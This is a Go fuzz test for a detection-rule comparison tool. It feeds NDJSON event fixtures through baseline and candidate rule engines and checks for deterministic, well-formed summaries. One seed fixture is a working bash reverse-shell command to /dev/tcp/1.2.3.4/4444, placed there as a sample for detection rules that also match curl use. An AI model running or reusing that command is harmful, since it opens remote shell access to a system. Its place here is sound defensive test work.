package policyimpact

import (
	"encoding/json"
	"strings"
	"testing"

	"github.com/perplexityai/numbat/internal/model"
	"github.com/perplexityai/numbat/internal/rule"
)

// FuzzCompareInput feeds arbitrary NDJSON fixture bytes through Compare. The
// comparison must never panic, must be deterministic, must bound line size, and
// must always produce a well-formed summary (with schema version and terminal
// gate outcomes) regardless of input. A malformed line stops the run as
// partial rather than crashing or silently skipping.
func FuzzCompareInput(f *testing.F) {
	base := mustEngine(f,
		rule.Rule{ID: "fuzz.base", Version: "1.0", Severity: model.SeverityHigh, Expr: `event.event_type == "command.exec" && event.command.contains("curl")`},
		rule.Rule{ID: "fuzz.seq", Version: "1.0", Severity: model.SeverityMedium, Sequence: &rule.SequenceSpec{
			WithinEvents: 4,
			Steps: []rule.SequenceStep{
				{Expr: `event.event_type == "file.read" && event.file_path == "/a"`},
				{Expr: `event.event_type == "file.read" && event.file_path == "/b"`},
			},
		}},
	)
	cand := mustEngine(f,
		rule.Rule{ID: "fuzz.base", Version: "2.0", Severity: model.SeverityCritical, Enforce: boolPtr(true), Expr: `event.event_type == "command.exec" && event.command.contains("curl")`},
		rule.Rule{ID: "fuzz.seq", Version: "1.0", Severity: model.SeverityMedium, Sequence: &rule.SequenceSpec{
			WithinEvents: 4,
			Steps: []rule.SequenceStep{
				{Expr: `event.event_type == "file.read" && event.file_path == "/a"`},
				{Expr: `event.event_type == "file.read" && event.file_path == "/c"`},
			},
		}},
		rule.Rule{ID: "fuzz.extra", Version: "1.0", Severity: model.SeverityLow, Expr: `event.event_type == "file.read"`},
	)

	seeds := []string{
		"",
		"\n\n",
		"{",
		`{"record_type":"finding","rule_id":"x"}`,
		`{"record_type":"event","event_id":"e1"}`,
		eventLine(f, cmdEvent("e1", "curl https://example.invalid/")),
		eventLine(f, cmdEvent("e1", `bash -i >& /dev/tcp/1.2.3.4/4444 0>&1`)) + "\n" + eventLine(f, cmdEvent("e2", "echo ok")),
		eventLine(f, sessionFileEvent("f1", "s1", "/a")) + "\n" + eventLine(f, sessionFileEvent("f2", "s1", "/b")) + "\n" + eventLine(f, sessionFileEvent("f3", "s1", "/c")),
		"{\"schema_version\":\"0.5.0\",\"event_id\":\"bad\"}\n",
	}
	for _, seed := range seeds {
		f.Add([]byte(seed))
	}

	f.Fuzz(func(t *testing.T, data []byte) {
		sink1 := &captureSink{}
		summary1, err := Compare(strings.NewReader(string(data)), base, cand, Options{
			Gates: AllGates(),
		}, sink1)
		if err != nil {
			t.Fatalf("Compare returned unexpected error: %v", err)
		}
		if summary1.Type != RecordSummary || summary1.SchemaVersion != ResultSchemaVersion {
			t.Fatalf("bad summary envelope: %+v", summary1)
		}
		if summary1.Status != StatusCompleted && summary1.Status != StatusPartial {
			t.Fatalf("bad status %q", summary1.Status)
		}
		if summary1.Status == StatusPartial {
			if summary1.GateOutcome != GateOutcomeUnchecked || summary1.StoppedAt == nil {
				t.Fatalf("partial summary missing unchecked/stopped_at: %+v", summary1)
			}
		} else if summary1.StoppedAt != nil {
			t.Fatalf("completed summary has stopped_at: %+v", summary1.StoppedAt)
		}
		if summary1.EventsCompared < 0 || summary1.BaselineMatches < 0 || summary1.CandidateMatches < 0 {
			t.Fatalf("negative counts: %+v", summary1)
		}
		if len(summary1.Gates) != len(AllGates()) {
			t.Fatalf("gates = %+v, want all gates in canonical order", summary1.Gates)
		}
		for i, gate := range summary1.Gates {
			if gate.Gate != AllGates()[i] {
				t.Fatalf("gate order = %+v", summary1.Gates)
			}
		}

		// Determinism: the same input must produce byte-identical records and
		// summary.
		sink2 := &captureSink{}
		summary2, err := Compare(strings.NewReader(string(data)), base, cand, Options{
			Gates: AllGates(),
		}, sink2)
		if err != nil {
			t.Fatalf("Compare second run error: %v", err)
		}
		a, _ := json.Marshal(struct {
			S Summary
			C []CatalogChange
			E []EventResult
		}{summary1, sink1.catalogs, sink1.events})
		b, _ := json.Marshal(struct {
			S Summary
			C []CatalogChange
			E []EventResult
		}{summary2, sink2.catalogs, sink2.events})
		if string(a) != string(b) {
			t.Fatalf("non-deterministic comparison output")
		}
	})
}
